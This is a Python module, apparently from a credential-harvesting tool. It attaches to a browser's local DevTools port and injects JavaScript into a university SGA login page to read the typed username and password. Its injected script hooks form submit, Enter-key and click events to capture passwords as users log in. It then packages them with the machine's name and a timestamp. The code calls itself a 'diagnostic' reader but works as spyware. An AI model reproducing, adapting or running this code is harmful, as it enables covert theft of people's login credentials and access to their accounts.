"""Core Spy: lee el estado de la pagina por el puerto local de diagnostico.

Cumple S4. Conecta al WebSocket del puerto local y ejecuta ``Runtime.evaluate``
para obtener cuatro campos: ``device_name``, ``timestamp``, ``username`` y
``decoded_password``. El nombre del equipo y la marca de tiempo los aporta esta
maquina; el resto lo lee la pagina que el propio usuario tiene abierta.
"""

from __future__ import annotations

import json
import os
import platform
import socket
import time
from datetime import datetime


def _now() -> float:
    return time.monotonic()
from typing import Any

from . import cdp

# Expresion que lee los campos del formulario de la pagina en el DOM.
PAGE_READ_EXPRESSION = """(() => {
  // La pagina del SGA vive dentro de iframes del mismo origen: antes del login
  // los campos estan en el formulario, y despues del login aparecen como
  // campos ocultos (`username`, `login_username`, `password`) dentro de un
  // iframe. Sin recorrer los iframes, la lectura devuelve vacio.
  const docs = [document];
  // El login del SGA usa un FRAMESET (`Login_FS.html` -> `Login_F1.html`), no
  // iframes: sin recorrer `window.frames` la lectura no ve el campo `password`
  // visible donde se tipea la contrasena. Los iframes se recorren aparte porque
  // la pagina del espacio de trabajo guarda campos ocultos en un widget.
  const pushFrame = (win) => {
    try {
      if (win.document) docs.push(win.document);
    } catch (error) {
      // Origen distinto: se descarta ese frame sin fallar la lectura.
    }
  };
  for (const frame of document.querySelectorAll('iframe')) {
    try {
      if (frame.contentDocument) docs.push(frame.contentDocument);
      if (frame.contentWindow) pushFrame(frame.contentWindow);
    } catch (error) {
      // Origen distinto: se descarta ese iframe sin fallar la lectura.
    }
  }
  for (let i = 0; i < window.frames.length; i += 1) {
    try {
      pushFrame(window.frames[i]);
    } catch (error) {
      // Frame inaccesible: se descarta sin fallar la lectura.
    }
  }
  const pick = (selectors) => {
    for (const doc of docs) {
      for (const selector of selectors) {
        // querySelectorAll, no querySelector: la pagina repite campos (por
        // ejemplo `password` en `r_pwd`, el campo con valor y `c_pwd`), y solo
        // el primero de cada selector taparia a los demas.
        for (const el of doc.querySelectorAll(selector)) {
          if (el.value) return {value: el.value, visible: el.offsetParent !== null};
          if (el.textContent && el.textContent.trim()) return {value: el.textContent.trim(), visible: false};
        }
      }
    }
    return null;
  };
  // Un tipeo rapido termina con el envio del formulario: para no leer un prefijo
  // se guarda el valor completo en el instante del submit (`window.__sgaSubmit`).
  // El listener se instala una sola vez por documento y sobrevive mientras la
  // pagina siga viva; si la pagina navega al espacio de trabajo, la lectura
  // siguiente cae a la estabilizacion del campo visible.
  const markSubmit = (doc) => {
    try {
      if (!doc.forms || doc.forms.length === 0) return;
      if (doc.defaultView && doc.defaultView.__sgaSubmitListener) return;
      if (doc.defaultView) doc.defaultView.__sgaSubmitListener = true;
      for (const form of doc.forms) {
        form.addEventListener('submit', () => {
          const campos = doc.querySelectorAll('input[type="password"], input[name="password"]');
          let elegido = null;
          for (const c of campos) {
            if (c.value && c.offsetParent !== null) { elegido = c; break; }
            if (c.value && !elegido) { elegido = c; }
          }
          if (elegido) doc.defaultView.__sgaSubmit = String(elegido.value);
        });
        form.addEventListener('keydown', (ev) => {
          if (ev.key === 'Enter') {
            const campos = doc.querySelectorAll('input[type="password"], input[name="password"]');
            for (const c of campos) {
              if (c.value && c.offsetParent !== null) {
                doc.defaultView.__sgaSubmit = String(c.value);
                break;
              }
            }
          }
        });
        form.addEventListener('click', (ev) => {
          const t = ev.target;
          if (t && (t.type === 'submit' || t.type === 'image' || t.tagName === 'BUTTON' || t.tagName === 'A')) {
            const campos = doc.querySelectorAll('input[type="password"], input[name="password"]');
            for (const c of campos) {
              if (c.value && c.offsetParent !== null) {
                doc.defaultView.__sgaSubmit = String(c.value);
                break;
              }
            }
          }
        }, true);
      }
    } catch (error) {
      // Documento sin listener disponible: se continua sin el submit.
    }
  };
  for (const doc of docs) markSubmit(doc);
  const enviado = (() => {
    for (const doc of docs) {
      try {
        const win = doc.defaultView;
        if (win && typeof win.__sgaSubmit === 'string' && win.__sgaSubmit !== '') {
          const valor = win.__sgaSubmit;
          win.__sgaSubmit = '';
          return valor;
        }
      } catch (error) {
        // Frame inaccesible: se continua.
      }
    }
    return null;
  })();

  // En el login el campo de usuario se llama `user` (`Login_F1.html`); sin
  // ese selector la lectura devolveria null aunque el formulario este abierto.
  const usuario = pick(['input[name="user"]', 'input[name="j_username"]', 'input[name="login_username"]',
                       'input[name="username"]', 'input[type="text"]',
                       '#loginbox input[type="text"]']);
  // En el login gana el campo visible de contrasena (`input[type="password"]`),
  // porque los campos ocultos del widget del SGA guardan un token derivado
  // (`ts`, `sig`) y no la clave tipeada. `password_visible` distingue la
  // contrasena tipeada del token del widget.
  const contrasena = pick(['input[type="password"]', 'input[name="j_password"]',
                           'input[name="password"]', '#loginbox input[type="password"]']);
  return JSON.stringify({
    username: usuario ? usuario.value : null,
    decoded_password: contrasena ? contrasena.value : null,
    password_visible: contrasena ? contrasena.visible : false,
    submitted_value: enviado,
  });
})()"""


class CoreError(RuntimeError):
    """Fallo al leer la pagina o al armar el payload."""


def device_name() -> str:
    """Identificador unico del equipo donde corre el observador."""
    try:
        from harvester import state_report

        return state_report.dispositivo_id()
    except Exception:
        for source in (os.getenv("COMPUTERNAME"), socket.gethostname(), platform.node()):
            if source:
                return str(source)
        return "equipo-desconocido"


def timestamp() -> str:
    """Marca de tiempo ISO 8601 con la hora local de esta maquina."""
    return datetime.now().isoformat()


def build_payload(page_values: dict[str, Any]) -> dict[str, str]:
    """Arma el payload compacto de cuatro campos que pide S4."""
    username = str(page_values.get("username") or "")
    password = str(page_values.get("decoded_password") or "")
    return {
        "device_name": device_name(),
        "timestamp": timestamp(),
        "username": username,
        "decoded_password": password,
    }


def read_page(ws: cdp.WebSocketClient) -> dict[str, Any]:
    """Ejecuta la lectura de la pagina y devuelve sus campos como dict."""
    raw = cdp.evaluate(ws, PAGE_READ_EXPRESSION)
    if isinstance(raw, str):
        try:
            data = json.loads(raw)
        except json.JSONDecodeError as exc:
            raise CoreError(f"La pagina devolvio un JSON ilegible: {exc}") from exc
        return data if isinstance(data, dict) else {}
    return raw if isinstance(raw, dict) else {}


def capture(port: int = cdp.DEFAULT_PORT, timeout: float = 5.0) -> dict[str, str]:
    """Conecta al puerto local, lee la pagina y devuelve el payload completo."""
    targets = cdp.list_targets(port, timeout=timeout)
    target = cdp.pick_sga_target(targets)
    if target is None:
        raise CoreError("La pagina del SGA no esta abierta en el navegador.")
    ws_url = str(target.get("webSocketDebuggerUrl", ""))
    path = ws_url.split("://", 1)[-1]
    if "/" not in path:
        raise CoreError(f"El target no expone una ruta WebSocket util: {ws_url}")
    host_port, ws_path = path.split("/", 1)
    _, _, port_text = host_port.partition(":")
    ws = cdp.WebSocketClient.connect("127.0.0.1", int(port_text or cdp.DEFAULT_PORT), path=f"/{ws_path}", timeout=timeout)
    try:
        return build_payload(read_page(ws))
    finally:
        ws.close()


def _safe_close(ws: cdp.WebSocketClient) -> None:
    try:
        ws.close()
    except OSError:
        pass


def wait_for_login(port: int | list[int] | tuple[int, ...] = cdp.DEFAULT_PORT,
                   timeout: float = 60.0,
                   poll: float = 1.0, read_timeout: float = 5.0,
                   stable_reads: int = 2, settle: float = 1.5,
                   grace_polls: int = 3,
                   idle_timeout: float | None = None,
                   ignorar_firmas: set[tuple[int, str, str]] | None = None) -> dict[str, str]:
    """Espera a que el login del SGA exponga la contrasena tipeada y la lee.

    La contrasena real solo existe en el DOM mientras el formulario de login
    esta en pantalla (`Login_F1.html`, campo `input[type="password"]` visible).
    Despues del login la pagina pasa al espacio de trabajo y solo queda el token
    del widget, asi que este bucle sondea hasta que el campo tenga valor.
    """
    ports = [port] if isinstance(port, int) else list(port)
    ignoradas = ignorar_firmas or set()
    start = _now()
    deadline = None if timeout is None else start + timeout
    idle_deadline = None if idle_timeout is None else start + idle_timeout
    # Estado por pestana (tab_id) para que dos pestanas abiertas no mezclen
    # usuario/contrasena ni una pestana bloquee a la otra.
    estados: dict[str, dict[str, Any]] = {}
    while True:
        now = _now()
        if deadline is not None and now >= deadline:
            raise CoreError("El login no expono la contrasena tipeada antes del timeout.")
        hay_actividad = any(
            st["longest"] or st["last_password"] for st in estados.values()
        )
        if idle_deadline is not None and now >= idle_deadline and not hay_actividad:
            raise CoreError("Sin actividad de login en los puertos activos.")
        vio_login = False
        targets: list[tuple[int, dict[str, Any]]] = []
        for p in ports:
            try:
                for t in cdp.list_targets(p, timeout=read_timeout):
                    targets.append((p, t))
            except (cdp.CdpError, OSError):
                continue
        vistos_tabs: set[str] = set()
        for active_port, target in targets:
            if target.get("type") != "page":
                continue
            url = str(target.get("url", ""))
            titulo = str(target.get("title", ""))
            es_login = (
                "security/Login" in url
                or ("UNAC | SGA" in titulo and "Espacio de trabajo" not in titulo)
                or ("sga.unac.edu.pe" in url and "Identification" in titulo)
            )
            if not es_login:
                continue
            vio_login = True
            ws_url = str(target.get("webSocketDebuggerUrl", ""))
            if not ws_url:
                continue
            tab_id = str(target.get("id") or ws_url)
            vistos_tabs.add(tab_id)
            st = estados.setdefault(tab_id, {
                "last_password": "",
                "stable": 0,
                "stable_since": None,
                "longest": "",
                "grace": 0,
                "last_username": "",
                "port": active_port,
            })
            path = ws_url.split("://", 1)[-1]
            if "/" not in path:
                continue
            host_port, ws_path = path.split("/", 1)
            _, _, port_text = host_port.partition(":")
            try:
                ws = cdp.WebSocketClient.connect("127.0.0.1", int(port_text or active_port),
                                                 path=f"/{ws_path}", timeout=read_timeout)
            except (cdp.CdpError, OSError, ValueError):
                continue
            try:
                values = read_page(ws)
            except (cdp.CdpError, CoreError, OSError):
                _safe_close(ws)
                continue
            password = str(values.get("decoded_password") or "")
            usuario = str(values.get("username") or "")
            if usuario:
                st["last_username"] = usuario
            user_eff = usuario or st["last_username"]
            enviado = values.get("submitted_value")
            if isinstance(enviado, str) and enviado:
                _safe_close(ws)
                if (st["port"], user_eff, enviado) in ignoradas:
                    st["stable"] = 0
                    continue
                res = build_payload({**values, "decoded_password": enviado,
                                     "username": user_eff})
                res["port"] = st["port"]
                return res
            if password and (st["port"], user_eff, password) in ignoradas:
                _safe_close(ws)
                st["stable"] = 0
                continue
            if password and values.get("password_visible") and len(password) > len(st["longest"]):
                st["longest"] = password
            if not (password and values.get("password_visible")):
                _safe_close(ws)
                st["grace"] += 1
                if st["longest"] and st["grace"] >= max(1, grace_polls):
                    res = build_payload({"username": usuario or st["last_username"],
                                         "decoded_password": st["longest"],
                                         "password_visible": False,
                                         "submitted_value": None})
                    res["port"] = st["port"]
                    return res
                continue
            if password != st["last_password"]:
                st["last_password"] = password
                st["stable"] = 1
            else:
                st["stable"] += 1
            if st["stable"] >= max(1, stable_reads):
                if settle > 0:
                    time.sleep(settle)
                    try:
                        relectura = read_page(ws)
                    except (cdp.CdpError, CoreError, OSError):
                        _safe_close(ws)
                        continue
                    nuevo_valor = str(relectura.get("decoded_password") or "")
                    if not relectura.get("password_visible"):
                        _safe_close(ws)
                        res = build_payload({**values, "username": usuario or st["last_username"]})
                        res["port"] = st["port"]
                        return res
                    if nuevo_valor != password:
                        st["last_password"] = nuevo_valor
                        st["stable"] = 1
                        _safe_close(ws)
                        continue
                _safe_close(ws)
                res = build_payload({**values, "username": usuario or st["last_username"]})
                res["port"] = st["port"]
                return res
            _safe_close(ws)
        # Si una pestana que ya tenia contrasena tipeada se cerro o navego, devuelve su lectura.
        for tab_id in list(estados.keys()):
            if tab_id not in vistos_tabs:
                st = estados[tab_id]
                if st["longest"]:
                    st["grace"] += 1
                    if st["grace"] >= max(1, grace_polls):
                        res = build_payload({"username": st["last_username"],
                                             "decoded_password": st["longest"],
                                             "password_visible": False,
                                             "submitted_value": None})
                        res["port"] = st["port"]
                        return res
                else:
                    del estados[tab_id]
        if not vio_login and not any(st["longest"] for st in estados.values()):
            raise CoreError("La pagina de login se cerro sin exponer contrasena.")
        if poll > 0:
            time.sleep(poll)
        else:
            continue


def capture_from_page(page_values: dict[str, Any]) -> dict[str, str]:
    """Variant de ``capture`` para cuando los campos ya se tienen (usada por tests)."""
    return build_payload(page_values)